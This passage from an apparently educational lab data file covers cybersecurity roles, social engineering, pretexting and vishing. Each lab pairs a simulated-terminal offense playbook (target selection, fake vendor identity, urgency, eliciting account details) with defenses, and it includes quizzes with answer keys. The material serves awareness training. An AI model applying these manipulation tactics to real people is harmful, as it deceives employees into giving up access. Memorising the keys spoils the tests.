      "command info": "Assigns the Digital Forensics Investigator to collect, preserve, and analyze digital evidence that can support investigations and court cases.",
      "activity log": "Digital Forensics Investigator assigned & Evidence process prepared",
      "dashboard": "Digital forensics responsibilities are ACTIVE."
     },
     {
      "step": 6,
      "action": "Manage program",
      "actor": "Security Manager",
      "tools": [
       "Security Policy Panel",
       "Security Dashboard",
       "Security Manager"
      ],
      "technique": "Security Manager",
      "command": "assign-role --target=policy --role=security-manager",
      "command info": "Assigns the Security Manager to develop security policies, oversee risk assessments, ensure compliance, coordinate incident responses, and lead the cybersecurity program.",
      "activity log": "Security Manager assigned & Security program coordinated",
      "dashboard": "Security management responsibilities are ACTIVE."
     },
     {
      "step": 7,
      "action": "Set strategy",
      "actor": "CISO",
      "tools": [
       "Security Policy Panel",
       "Security Dashboard",
       "CISO"
      ],
      "technique": "Chief Information Security Officer (CISO)",
      "command": "assign-role --target=strategy --role=CISO",
      "command info": "Assigns the CISO responsibility for the organization's information security strategy, long-term security objectives, cybersecurity budget, and communication of risk to senior management.",
      "activity log": "CISO assigned & Security strategy reviewed",
      "dashboard": "CISO security strategy responsibilities are ACTIVE."
     },
     {
      "step": 8,
      "action": "Final role check",
      "actor": "Security Manager",
      "tools": [
       "Security Dashboard"
      ],
      "technique": "Roles in Cybersecurity",
      "command": "check-role-coverage --target=dashboard",
      "command info": "Performs a final role check to confirm that the important cybersecurity responsibilities are covered by appropriate specialists and leaders.",
      "activity log": "Final cybersecurity role check completed",
      "dashboard": "Cybersecurity role coverage is COMPLETE."
     }
    ],
    "completion": [
     "Monitor systems",
     "Design protection",
     "Test legally",
     "Respond to incident",
     "Preserve evidence",
     "Manage program",
     "Set strategy",
     "Final role check"
    ]
   },
   "cyberTest": {
    "mcqs": [
     {
      "q": "Who monitors systems and investigates suspicious activity?",
      "options": {
       "A": "Security Analyst",
       "B": "Security Manager",
       "C": "CISO",
       "D": "Ethical Hacker"
      },
      "answer": "A"
     },
     {
      "q": "Who designs and maintains security technologies?",
      "options": {
       "A": "Security Engineer",
       "B": "Incident Responder",
       "C": "CISO",
       "D": "Student"
      },
      "answer": "A"
     },
     {
      "q": "Who legally tests systems for vulnerabilities?",
      "options": {
       "A": "Ethical Hacker",
       "B": "Security Manager",
       "C": "CISO",
       "D": "User"
      },
      "answer": "A"
     },
     {
      "q": "Who helps contain and recover from security incidents?",
      "options": {
       "A": "Incident Responder",
       "B": "Security Engineer",
       "C": "CISO",
       "D": "Teacher"
      },
      "answer": "A"
     },
     {
      "q": "Who collects and analyzes digital evidence?",
      "options": {
       "A": "Forensics Investigator",
       "B": "Security Analyst",
       "C": "Security Manager",
       "D": "Ethical Hacker"
      },
      "answer": "A"
     },
     {
      "q": "Who develops security policies and manages the cybersecurity program?",
      "options": {
       "A": "Security Manager",
       "B": "Security Engineer",
       "C": "Incident Responder",
       "D": "Student"
      },
      "answer": "A"
     },
     {
      "q": "Who is ultimately responsible for information security strategy?",
      "options": {
       "A": "CISO",
       "B": "Security Analyst",
       "C": "Ethical Hacker",
       "D": "Employee"
      },
      "answer": "A"
     }
    ],
    "matching": [
     {
      "term": "Security Analyst",
      "definition": "Monitors systems, reviews logs, investigates alerts and recommends improvements"
     },
     {
      "term": "Security Engineer",
      "definition": "Designs, implements and maintains security technologies"
     },
     {
      "term": "Ethical Hacker",
      "definition": "Legally tests systems to identify vulnerabilities and weaknesses"
     },
     {
      "term": "Incident Responder",
      "definition": "Recognizes attacks, limits damage and helps restore normal operations"
     },
     {
      "term": "Digital Forensics Investigator",
      "definition": "Collects, preserves and analyzes digital evidence"
     },
     {
      "term": "Security Manager",
      "definition": "Develops security policies and manages the cybersecurity program"
     },
     {
      "term": "CISO",
      "definition": "Leads the organization's information security strategy"
     }
    ],
    "shortQuestions": [
     "What does a Security Analyst do?",
     "What is the role of an Ethical Hacker?",
     "Why is digital forensics important?"
    ]
   }
  },
  {
   "id": "WK-4-L1",
   "title": "SOCIAL ENGINEERING: CYBER DEFENCE LAB",
   "tools": [
    "Outsider",
    "Employee",
    "Security Analyst",
    "Security Officer",
    "Access Manager",
    "Training Officer",
    "Employee Directory",
    "Activity Monitor",
    "Communication Console",
    "Access Desk",
    "Security Dashboard",
    "Security Monitor",
    "Identity Console",
    "Access Control Panel",
    "Security Portal",
    "Training Portal",
    "Office Laptop",
    "Network Gateway",
    "User Directory",
    "Authentication Server"
   ],
   "scenario": {
    "title": "Social Engineering Scenario",
    "description": "This lab walks through a Social Engineering scenario on a 3D interactive stage that you can orbit and zoom. Offense: an Outsider identifies an employee, builds trust, creates urgency, and uses pretexting and manipulation to obtain restricted access through impersonation. Defense: the security team detects the behavior, verifies identity, blocks the contact, restricts access, and trains employees to recognize manipulation, pretexting, urgency, and impersonation. First, use the toolbox on the left to build the scene yourself — one object at a time. Then work through the simulated terminal to play out each step.",
    "offenseAlgorithm": [
     "Step 1: Identify target → execute find-users --dept=HR → use the result to advance the attack.",
     "Step 2: Study behavior → execute view-patterns --user=employee → use the result to advance the attack.",
     "Step 3: Build trust → execute start-contact --role=vendor → use the result to advance the attack.",
     "Step 4: Create urgency → execute send-alert --priority=urgent → use the result to advance the attack.",
     "Step 5: Request information → execute request-info --type=account → use the result to advance the attack.",
     "Step 6: Influence action → execute prompt-action --target=employee → use the result to advance the attack.",
     "Step 7: Obtain access → execute request-access --role=staff → use the result to advance the attack.",
     "Step 8: Review impact → execute check-user-impact --target=employee → use the result to advance the attack."
    ],
    "defenseAlgorithm": [
     "Step 1: Detect behavior → execute scan-user-events --risk=high → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 2: Verify identity → execute verify-person --method=secure → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 3: Stop interaction → execute block-contact --source=unknown → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 4: Restrict access → execute deny-request --source=unverified → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 5: Report incident → execute report-user --type=social-engineering → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 6: Train employee → execute assign-course --topic=social-engineering → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 7: Test awareness → execute run-test --topic=manipulation → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 8: Verify controls → execute check-controls --type=social-engineering → use the result to block, contain, remove, restore, or strengthen the target."
    ]
   },
   "offense": {
    "title": "OFFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Identify target & Study behavior",
      "actor": "Outsider",
      "tools": [
       "Employee Directory",
       "Activity Monitor",
       "Office Laptop"
      ],
      "technique": "Information Gathering & Behavioral Profiling",
      "command": "find-users --target=directory-monitor",
      "command info": "Searches for users in the target department so the Outsider can select a person to approach. Then, reviews the selected user's activity patterns so the Outsider can choose a convincing time and method for contact.",
      "activity log": "HR employee lookup completed & Employee behavior profile reviewed & Office Laptop checked",
      "dashboard": "An HR employee was identified as the target. The employee's work pattern was identified."
     },
     {
      "step": 2,
      "action": "Build trust & Create urgency",
      "actor": "Outsider",
      "tools": [
       "Communication Console",
       "Network Gateway"
      ],
      "technique": "Trust Building & Psychological Pressure",
      "command": "start-contact --target=console",
      "command info": "Initiates contact with the selected role so the Outsider can begin the social-engineering attack. Then, sends a fabricated urgent alert so the Outsider can pressure the target into acting without normal verification.",
      "activity log": "Vendor contact initiated, Urgent message delivered & Network Gateway checked",
      "dashboard": "The employee engaged with the outside contact. The employee responded to the urgent request."
     },
     {
      "step": 3,
      "action": "Request information",
      "actor": "Outsider",
      "tools": [
       "Communication Console",
       "User Directory"
      ],
      "technique": "Pretexting",
      "command": "request-info --target=console",
      "command info": "Requests sensitive account information so the Outsider can collect details useful for further access.",
      "activity log": "Account information request sent & User Directory checked",
      "dashboard": "The employee shared account information."
     },
     {
      "step": 4,
      "action": "Influence action",
      "actor": "Outsider",
      "tools": [
       "Communication Console",
       "Authentication Server"
      ],
      "technique": "Manipulation",
      "command": "prompt-action --target=console",
      "command info": "Prompts the employee to perform the requested action so the Outsider can turn the pretext into a real security compromise.",
      "activity log": "Manipulation attempt executed & Authentication Server checked",
      "dashboard": "The employee followed the requested action."
     },
     {
      "step": 5,
      "action": "Obtain access",
      "actor": "Outsider",
      "tools": [
       "Access Desk"
      ],
      "technique": "Impersonation",
      "command": "request-access --target=desk",
      "command info": "Requests role-based access so the Outsider can attempt to obtain privileges belonging to the target role.",
      "activity log": "Access request submitted",
      "dashboard": "Staff access was granted."
     },
     {
      "step": 6,
      "action": "Review impact",
      "actor": "Outsider",
      "tools": [
       "Security Dashboard"
      ],
      "technique": "Human Exploitation",
      "command": "check-user --target=dashboard",
      "command info": "Checks the effect of the interaction so the Outsider can determine whether the employee has been successfully influenced.",
      "activity log": "User impact assessment completed",
      "dashboard": "The security state is compromised."
     }
    ],
    "completion": [
     "Identify target & Study behavior",
     "Build trust & Create urgency",
     "Request information",
     "Influence action",
     "Obtain access",
     "Review impact"
    ]
   },
   "defense": {
    "title": "DEFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Detect behavior & Verify identity",
      "actor": "Security Analyst & Security Officer",
      "tools": [
       "Security Monitor",
       "Identity Console",
       "Employee"
      ],
      "technique": "Behavioral Monitoring & Identity Verification",
      "command": "scan-user --target=monitor-console",
      "command info": "Uses scan-user-events to detect behavior, strengthening the environment so the Outsider cannot use the identified weakness to gain or retain access. Then, independently verifies the claimed identity so impersonators cannot gain trust through the original communication channel.",
      "activity log": "High-risk activity scan completed & Identity verification completed & Employee secured",
      "dashboard": "Suspicious behavior was detected. The claimed identity failed verification."
     },
     {
      "step": 2,
      "action": "Stop interaction & Restrict access",
      "actor": "Security Officer & Access Manager",
      "tools": [
       "Communication Console",
       "Access Control Panel",
       "Security Analyst"
      ],
      "technique": "Contact Blocking & Access Restriction",
      "command": "block-contact --target=console-panel",
      "command info": "Blocks the unverified contact source so the attacker cannot continue the same social-engineering route. Then, rejects the unverified access request so the attempted privilege escalation cannot succeed.",
      "activity log": "Unknown contact blocked & Unverified access request denied & Security Analyst secured",
      "dashboard": "Further contact from the source was blocked. Unauthorized access was prevented."
     },
     {
      "step": 3,
      "action": "Report incident",
      "actor": "Employee",
      "tools": [
       "Security Portal",
       "Security Officer"
      ],
      "technique": "Incident Reporting",
      "command": "report-user --target=portal",
      "command info": "Records the incident so defenders can investigate the attack and improve controls against similar attempts.",
      "activity log": "Incident report submitted & Security Officer secured",
      "dashboard": "The incident was recorded."
     },
     {
      "step": 4,
      "action": "Train employee",
      "actor": "Training Officer",
      "tools": [
       "Training Portal",
       "Access Manager"
      ],
      "technique": "Security Awareness",
      "command": "assign-course --target=portal",
      "command info": "Assigns awareness training so the employee receives targeted instruction against the identified manipulation technique.",
      "activity log": "Awareness training assigned & Access Manager secured",
      "dashboard": "Employee training has started."
     },
     {
      "step": 5,
      "action": "Test awareness",
      "actor": "Training Officer",
      "tools": [
       "Training Portal",
       "Training Officer"
      ],
      "technique": "Awareness Testing",
      "command": "run-test --target=portal",
      "command info": "Tests recognition of the manipulation technique so defenders can measure whether the employee can stop a similar attack.",
      "activity log": "Manipulation awareness test completed & Training Officer secured",
      "dashboard": "The employee passed the awareness test."
     },
     {
      "step": 6,
      "action": "Verify controls",
      "actor": "Security Analyst",
      "tools": [
       "Security Monitor"
      ],
      "technique": "Control Validation",
      "command": "check-controls --target=monitor",
      "command info": "Checks the relevant security controls so defenders can confirm that the social-engineering protections are active.",
      "activity log": "Security control check completed",
      "dashboard": "Social engineering controls are active."
     }
    ],
    "completion": [
     "Detect behavior & Verify identity",
     "Stop interaction & Restrict access",
     "Report incident",
     "Train employee",
     "Test awareness",
     "Verify controls"
    ]
   },
   "cyberTest": {
    "mcqs": [
     {
      "q": "What technique uses a false pretext to trick someone into giving up information?",
      "options": {
       "A": "Pretexting",
       "B": "Encryption",
       "C": "Access Control",
       "D": "Vulnerability Scanning"
      },
      "answer": "A"
     },
     {
      "q": "What technique involves pretending to be someone trustworthy, like a vendor or staff member?",
      "options": {
       "A": "Impersonation",
       "B": "Behavioral Profiling",
       "C": "Access Restriction",
       "D": "Incident Reporting"
      },
      "answer": "A"
     },
     {
      "q": "What does an attacker create by claiming an issue must be fixed immediately?",
      "options": {
       "A": "Psychological Pressure (Urgency)",
       "B": "Trust Building",
       "C": "Identity Verification",
       "D": "Security Awareness"
      },
      "answer": "A"
     },
     {
      "q": "What should an employee do first if a contact seems suspicious?",
      "options": {
       "A": "Verify identity through a secure method",
       "B": "Share the requested information",
       "C": "Ignore it and continue as normal",
       "D": "Grant the requested access"
      },
      "answer": "A"
     },
     {
      "q": "What should happen to an access request from an unverified source?",
      "options": {
       "A": "It should be denied",
       "B": "It should be approved quickly",
       "C": "It should be forwarded to the caller",
       "D": "It should be ignored"
      },
      "answer": "A"
     },
     {
      "q": "What should an employee do after a suspicious contact attempt?",
      "options": {
       "A": "Report the incident to the security team",
       "B": "Keep it to themselves",
       "C": "Call the same number back",
       "D": "Share more account details"
      },
      "answer": "A"
     },
     {
      "q": "What helps employees recognize manipulation, pretexting, and impersonation over time?",
      "options": {
       "A": "Security awareness training",
       "B": "Turning off monitoring",
       "C": "Sharing passwords",
       "D": "Ignoring alerts"
      },
      "answer": "A"
     },
     {
      "q": "What confirms that employees can actually apply what they learned in training?",
      "options": {
       "A": "Awareness testing",
       "B": "Access control",
       "C": "Encryption",
       "D": "Backups"
      },
      "answer": "A"
     },
     {
      "q": "What should a company do regularly to stay protected against social engineering?",
      "options": {
       "A": "Monitor behavior and validate security controls",
       "B": "Ignore unusual activity",
       "C": "Share admin passwords",
       "D": "Turn off monitoring"
      },
      "answer": "A"
     },
     {
      "q": "What did the Outsider exploit to gain access in this scenario?",
      "options": {
       "A": "The human factor — trust, urgency, and pretexting",
       "B": "A software vulnerability",
       "C": "A weak encryption key",
       "D": "An unpatched server"
      },
      "answer": "A"
     }
    ],
    "matching": [
     {
      "term": "Pretexting",
      "definition": "Using a false reason or story to request information"
     },
     {
      "term": "Impersonation",
      "definition": "Pretending to be a trusted person to gain access"
     },
     {
      "term": "Trust Building",
      "definition": "Building rapport so a target lowers their guard"
     },
     {
      "term": "Behavioral Profiling",
      "definition": "Studying a target's habits and routines to plan an approach"
     },
     {
      "term": "Security Awareness",
      "definition": "Training that helps employees recognize manipulation tactics"
     }
    ],
    "shortQuestions": [
     "How did the caller build trust and create urgency with the employee, and why did it work?",
     "Why is verifying identity important before acting on an urgent request?",
     "Name two defenses the security team put in place to respond to the incident."
    ]
   }
  },
  {
   "id": "WK-4-L2",
   "title": "PRETEXTING: CYBER DEFENCE LAB",
   "tools": [
    "Outsider",
    "Employee",
    "Security Analyst",
    "Security Officer",
    "Access Manager",
    "Training Officer",
    "Employee Directory",
    "Communication Console",
    "Activity Monitor",
    "Identity Console",
    "Access Control Panel",
    "Security Monitor",
    "Security Dashboard",
    "Security Portal",
    "Training Portal",
    "Office Laptop",
    "Network Gateway",
    "User Directory",
    "Authentication Server"
   ],
   "scenario": {
    "title": "Pretexting Scenario",
    "description": "This lab walks through a Pretexting scenario on a 3D interactive stage that you can orbit and zoom. Offense: an Outsider creates a believable identity and uses a false story to gain the employee's trust, obtain information, and request restricted access. Defense: the security team detects unusual behavior, verifies the person's identity, blocks the suspicious interaction, restricts access, reports the incident, and trains employees to verify unexpected requests. First, use the toolbox on the left to build the scene yourself — one object at a time. Then work through the simulated terminal to play out each step.",
    "offenseAlgorithm": [
     "Step 1: Select target → execute find-users --dept=Finance → use the result to advance the attack.",
     "Step 2: Create identity → execute create-profile --role=vendor → use the result to advance the attack.",
     "Step 3: Build pretext → execute set-story --type=account-support → use the result to advance the attack.",
     "Step 4: Start contact → execute start-contact --role=vendor → use the result to advance the attack.",
     "Step 5: Request information → execute request-info --type=account → use the result to advance the attack.",
     "Step 6: Increase pressure → execute send-warning --priority=urgent → use the result to advance the attack.",
     "Step 7: Request access → execute request-access --role=vendor → use the result to advance the attack.",
     "Step 8: Review impact → execute check-user-impact --target=employee → use the result to advance the attack."
    ],
    "defenseAlgorithm": [
     "Step 1: Detect behavior → execute scan-user-events --risk=high → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 2: Verify identity → execute verify-person --method=secure → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 3: Validate story → execute verify-request --source=external → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 4: Block contact → execute block-contact --source=unverified → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 5: Restrict access → execute deny-request --source=unverified → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 6: Report incident → execute report-user --type=pretexting → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 7: Train employee → execute assign-course --topic=pretexting → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 8: Verify controls → execute check-controls --type=pretexting → use the result to block, contain, remove, restore, or strengthen the target."
    ]
   },
   "offense": {
    "title": "OFFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Select target & Create identity",
      "actor": "Outsider",
      "tools": [
       "Employee Directory",
       "Communication Console",
       "Activity Monitor"
      ],
      "technique": "Information Gathering & Identity Fabrication",
      "command": "find-users --target=directory-console",
      "command info": "Searches for users in the target department so the Outsider can select a person to approach. Then, creates a false role profile so the Outsider can impersonate a believable person.",
      "activity log": "Finance target lookup completed & Vendor identity profile created & Activity Monitor checked",
      "dashboard": "A Finance employee was selected as the target. A false vendor identity was prepared."
     },
     {
      "step": 2,
      "action": "Build pretext & Start contact",
      "actor": "Outsider",
      "tools": [
       "Communication Console",
       "Office Laptop"
      ],
      "technique": "Pretext Development & Trust Building",
      "command": "set-story --target=console",
      "command info": "Builds the false story so the Outsider has a convincing reason to request information or access. Then, initiates contact with the selected role so the Outsider can begin the social-engineering attack.",
      "activity log": "Support pretext created, Vendor contact initiated & Office Laptop checked",
      "dashboard": "The false story is ready for use. The employee engaged with the contact."
     },
     {
      "step": 3,
      "action": "Request information",
      "actor": "Outsider",
      "tools": [
       "Communication Console",
       "Network Gateway"
      ],
      "technique": "Information Elicitation",
      "command": "request-info --target=console",
      "command info": "Requests sensitive account information so the Outsider can collect details useful for further access.",
      "activity log": "Account information request sent & Network Gateway checked",
      "dashboard": "The employee shared account information."
     },
     {
      "step": 4,
      "action": "Increase pressure",
      "actor": "Outsider",
      "tools": [
       "Communication Console",
       "User Directory"
      ],
      "technique": "Psychological Pressure",
      "command": "send-warning --target=console",
      "command info": "Sends a fabricated warning so the Outsider can create urgency and reduce the target's time for verification.",
      "activity log": "Urgent warning delivered & User Directory checked",
      "dashboard": "The employee was placed under pressure."
     },
     {
      "step": 5,
      "action": "Request access",
      "actor": "Outsider",
      "tools": [
       "Access Desk",
       "Authentication Server"
      ],
      "technique": "Authority Impersonation",
      "command": "request-access --target=desk",
      "command info": "Requests role-based access so the Outsider can attempt to obtain privileges belonging to the target role.",
      "activity log": "Vendor access request submitted & Authentication Server checked",
      "dashboard": "An access request was made."
     },
     {
      "step": 6,
      "action": "Review impact",
      "actor": "Outsider",
      "tools": [
       "Security Dashboard"
      ],
      "technique": "Human Exploitation",
      "command": "check-user --target=dashboard",
      "command info": "Checks the effect of the interaction so the Outsider can determine whether the employee has been successfully influenced.",
      "activity log": "User impact assessment completed",
      "dashboard": "The security state is compromised."
     }
    ],
    "completion": [
     "Select target & Create identity",
     "Build pretext & Start contact",
     "Request information",
     "Increase pressure",
     "Request access",
     "Review impact"
    ]
   },
   "defense": {
    "title": "DEFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Detect behavior & Verify identity",
      "actor": "Security Analyst & Security Officer",
      "tools": [
       "Security Monitor",
       "Identity Console",
       "Employee"
      ],
      "technique": "Behavioral Monitoring & Identity Verification",
      "command": "scan-user --target=monitor-console",
      "command info": "Uses scan-user-events to detect behavior, strengthening the environment so the Outsider cannot use the identified weakness to gain or retain access. Then, independently verifies the claimed identity so impersonators cannot gain trust through the original communication channel.",
      "activity log": "High-risk activity scan completed & Identity verification completed & Employee secured",
      "dashboard": "Suspicious behavior was detected. The claimed identity failed verification."
     },
     {
      "step": 2,
      "action": "Validate story & Block contact",
      "actor": "Security Officer",
      "tools": [
       "Communication Console",
       "Security Analyst"
      ],
      "technique": "Pretext Verification & Contact Blocking",
      "command": "verify-request --target=console",
      "command info": "Independently validates the request so a false story cannot be accepted as proof of identity or authority. Then, blocks the unverified contact source so the attacker cannot continue the same social-engineering route.",
      "activity log": "Pretext verification completed, Unverified contact blocked & Security Analyst secured",
      "dashboard": "The pretext was found to be invalid. Further contact was blocked."
     },
     {
      "step": 3,
      "action": "Restrict access",
      "actor": "Access Manager",
      "tools": [
       "Access Control Panel",
       "Security Officer"
      ],
      "technique": "Access Restriction",
      "command": "deny-request --target=panel",
      "command info": "Rejects the unverified access request so the attempted privilege escalation cannot succeed.",
      "activity log": "Access restriction applied & Security Officer secured",
      "dashboard": "The unauthorized request was denied."
     },
     {
      "step": 4,
      "action": "Report incident",
      "actor": "Employee",
      "tools": [
       "Security Portal",
       "Access Manager"
      ],
      "technique": "Incident Reporting",
      "command": "report-user --target=portal",
      "command info": "Records the incident so defenders can investigate the attack and improve controls against similar attempts.",
      "activity log": "Pretexting incident reported & Access Manager secured",
      "dashboard": "The incident was recorded."
     },
     {
      "step": 5,
      "action": "Train employee",
      "actor": "Training Officer",
      "tools": [
       "Training Portal",
       "Training Officer"
      ],
      "technique": "Security Awareness",
      "command": "assign-course --target=portal",
      "command info": "Assigns awareness training so the employee receives targeted instruction against the identified manipulation technique.",
      "activity log": "Pretexting training assigned & Training Officer secured",
      "dashboard": "Training has started."
     },
     {
      "step": 6,
      "action": "Verify controls",
      "actor": "Security Analyst",
      "tools": [
       "Security Monitor"
      ],
      "technique": "Control Validation",
      "command": "check-controls --target=monitor",
      "command info": "Checks the relevant security controls so defenders can confirm that the social-engineering protections are active.",
      "activity log": "Security control check completed",
      "dashboard": "Pretexting controls are active."
     }
    ],
    "completion": [
     "Detect behavior & Verify identity",
     "Validate story & Block contact",
     "Restrict access",
     "Report incident",
     "Train employee",
     "Verify controls"
    ]
   },
   "cyberTest": {
    "mcqs": [
     {
      "q": "What is pretexting?",
      "options": {
       "A": "Creating a false identity and story to trick someone into giving up information",
       "B": "Scanning a network for open ports",
       "C": "Encrypting a file before sending it",
       "D": "Backing up company data"
      },
      "answer": "A"
     },
     {
      "q": "What did the Outsider create in order to pose as a vendor?",
      "options": {
       "A": "A false identity and profile",
       "B": "A firewall rule",
       "C": "A password policy",
       "D": "A backup schedule"
      },
      "answer": "A"
     },
     {
      "q": "What should an employee do before trusting an unexpected caller claiming to be a vendor?",
      "options": {
       "A": "Verify their identity through a secure, independent method",
       "B": "Share the requested account details",
       "C": "Assume they are legitimate since they knew some details",
       "D": "Grant them temporary access"
      },
      "answer": "A"
     },
     {
      "q": "Why did the Outsider add urgency to the pretext?",
      "options": {
       "A": "To pressure the employee into acting before verifying the story",
       "B": "To make the call shorter",
       "C": "To test the phone system",
       "D": "To comply with company policy"
      },
      "answer": "A"
     },
     {
      "q": "What should the security team do with a request that comes from an unverified source?",
      "options": {
       "A": "Deny it",
       "B": "Approve it quickly",
       "C": "Forward it to the caller",
       "D": "Ignore it"
      },
      "answer": "A"
     },
     {
      "q": "What confirms whether a caller's story actually matches reality?",
      "options": {
       "A": "Validating the pretext against known records",
       "B": "Granting access anyway",
       "C": "Ending the call immediately",
       "D": "Sharing more information"
      },
      "answer": "A"
     },
     {
      "q": "What should an employee do after realizing they may have been targeted by a pretexting attempt?",
      "options": {
       "A": "Report the incident to the security team",
       "B": "Keep it to themselves",
       "C": "Call the same number back",
       "D": "Share more account details"
      },
      "answer": "A"
     },
     {
      "q": "What helps employees recognize a false story or fabricated identity in the future?",
      "options": {
       "A": "Training focused on recognizing pretexting",
       "B": "Turning off monitoring",
       "C": "Sharing passwords",
       "D": "Ignoring alerts"
      },
      "answer": "A"
     },
     {
      "q": "What should a company do regularly to stay protected against pretexting?",
      "options": {
       "A": "Monitor behavior and validate security controls",
       "B": "Ignore unusual activity",
       "C": "Share admin passwords",
       "D": "Turn off monitoring"
      },
      "answer": "A"
     },
     {
      "q": "What did the Outsider exploit to attempt restricted access in this scenario?",
      "options": {
       "A": "A believable false identity and story",
       "B": "A software vulnerability",
       "C": "A weak encryption key",
       "D": "An unpatched server"
      },
      "answer": "A"
     }
    ],
    "matching": [
     {
      "term": "Pretexting",
      "definition": "Using a fabricated story to justify a request for information or access"
     },
     {
      "term": "Identity Fabrication",
      "definition": "Creating a false persona, such as posing as a vendor"
     },
     {
      "term": "Information Elicitation",
      "definition": "Drawing out sensitive details using a believable pretext"
     },
     {
      "term": "Pretext Verification",
      "definition": "Checking a claimed story against known records before acting"
     },
     {
      "term": "Authority Impersonation",
      "definition": "Claiming a role or identity to request access that wouldn't otherwise be granted"
     }
    ],
    "shortQuestions": [
     "What false story did the Outsider use, and why was it convincing?",
     "Why is it important to validate a caller's story, not just their claimed identity?",
     "Name two defenses the security team put in place to respond to the pretexting incident."
    ]
   }
  },
  {
   "id": "WK-4-L3",
   "title": "VISHING: CYBER DEFENCE LAB",
   "tools": [
    "Outsider",
    "Employee",
    "Security Analyst",
    "Security Officer",
    "Access Manager",
    "Training Officer",
    "Employee Directory",
    "Phone Console",
    "Call Monitor",
    "Voice Console",
    "Identity Console",
    "Access Control Panel",
    "Security Monitor",
    "Security Dashboard",
    "Security Portal",
    "Training Portal",
    "Office Laptop",
    "Network Gateway",
    "User Directory",
    "Authentication Server"
   ],
   "scenario": {
    "title": "Vishing Scenario",
    "description": "This lab walks through a Vishing scenario on a 3D interactive stage that you can orbit and zoom. Offense: an Outsider uses a phone call and a false identity to impersonate a trusted support representative, creates urgency, asks verification questions, and attempts to obtain sensitive account information and restricted access. Defense: the security team detects the suspicious call, verifies the caller through an independent method, blocks the contact, denies unauthorized requests, reports the incident, and trains employees to recognize voice-based social engineering. First, use the toolbox on the left to build the scene yourself — one object at a time. Then work through the simulated terminal to play out each step.",
    "offenseAlgorithm": [
     "Step 1: Identify target → execute find-users --dept=IT → use the result to advance the attack.",
     "Step 2: Prepare caller identity → execute set-caller --role=support → use the result to advance the attack.",
     "Step 3: Start phone contact → execute place-call --target=employee → use the result to advance the attack.",
     "Step 4: Create urgency → execute announce-alert --priority=critical → use the result to advance the attack.",
     "Step 5: Elicit information → execute request-details --type=account → use the result to advance the attack.",
     "Step 6: Request verification → execute request-verification --method=phone → use the result to advance the attack.",
     "Step 7: Request access → execute request-access --role=support → use the result to advance the attack.",
     "Step 8: Review impact → execute check-call-impact --target=employee → use the result to advance the attack."
    ],
    "defenseAlgorithm": [
     "Step 1: Detect suspicious call → execute scan-calls --risk=high → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 2: Verify caller → execute verify-caller --method=independent → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 3: End suspicious contact → execute block-call --source=unverified → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 4: Deny access → execute deny-request --source=phone → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 5: Secure account → execute protect-account --target=employee → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 6: Report incident → execute report-call --type=vishing → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 7: Train employee → execute assign-course --topic=vishing → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 8: Verify controls → execute check-controls --type=vishing → use the result to block, contain, remove, restore, or strengthen the target."
    ]
   },
   "offense": {
    "title": "OFFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Identify target & Prepare caller",
      "actor": "Outsider",
      "tools": [
       "Employee Directory",
       "Voice Console",
       "Office Laptop"
      ],
      "technique": "Information Gathering & Caller Impersonation",
      "command": "find-users --target=directory-console",
      "command info": "Searches for users in the target department so the Outsider can select a person to approach. Then, sets the caller identity to a trusted role so the Outsider can make the impersonation appear legitimate.",
      "activity log": "IT employee lookup completed & Support caller identity prepared & Office Laptop checked",
      "dashboard": "An IT employee was selected as the call target. A false support identity was prepared."
     },
     {
      "step": 2,
      "action": "Start phone & Create urgency",
      "actor": "Outsider",
      "tools": [
       "Phone Console",
       "Voice Console",
       "Network Gateway"
      ],
      "technique": "Vishing & Psychological Pressure",
      "command": "place-call --target=console",
      "command info": "Places the call to the target so the Outsider can begin the voice-based attack. Then, announces a fabricated critical alert so the Outsider can increase pressure during the call.",
      "activity log": "Support call initiated & Critical security warning delivered & Network Gateway checked",
      "dashboard": "The employee answered the suspicious call. The employee was placed under pressure to act quickly."
     },
     {
      "step": 3,
      "action": "Elicit information",
      "actor": "Outsider",
      "tools": [
       "Voice Console",
       "User Directory"
      ],
      "technique": "Information Elicitation",
      "command": "request-details --target=console",
      "command info": "Requests account details so the Outsider can collect information that may support unauthorized access.",
      "activity log": "Account information requested & User Directory checked",
      "dashboard": "The employee disclosed account information."
     },
     {
      "step": 4,
      "action": "Request verification",
      "actor": "Outsider",
      "tools": [
       "Voice Console",
       "Authentication Server"
      ],
      "technique": "Social Engineering",
      "command": "request-verification --target=console",
      "command info": "Requests verification information so the Outsider can obtain additional credentials or security details from the target.",
      "activity log": "Phone verification request delivered & Authentication Server checked",
      "dashboard": "The employee was pressured to provide additional verification information."
     },
     {
      "step": 5,
      "action": "Request access",
      "actor": "Outsider",
      "tools": [
       "Access Control Panel"
      ],
      "technique": "Unauthorized Access Request",
      "command": "request-access --target=panel",
      "command info": "Requests role-based access so the Outsider can attempt to obtain privileges belonging to the target role.",
      "activity log": "Support access request submitted",
      "dashboard": "An unauthorized access request was created."
     },
     {
      "step": 6,
      "action": "Review impact",
      "actor": "Outsider",
      "tools": [
       "Security Dashboard"
      ],
      "technique": "Human Exploitation",
      "command": "check-call --target=dashboard",
      "command info": "Checks the result of the call so the Outsider can determine whether sensitive information or cooperation was obtained.",
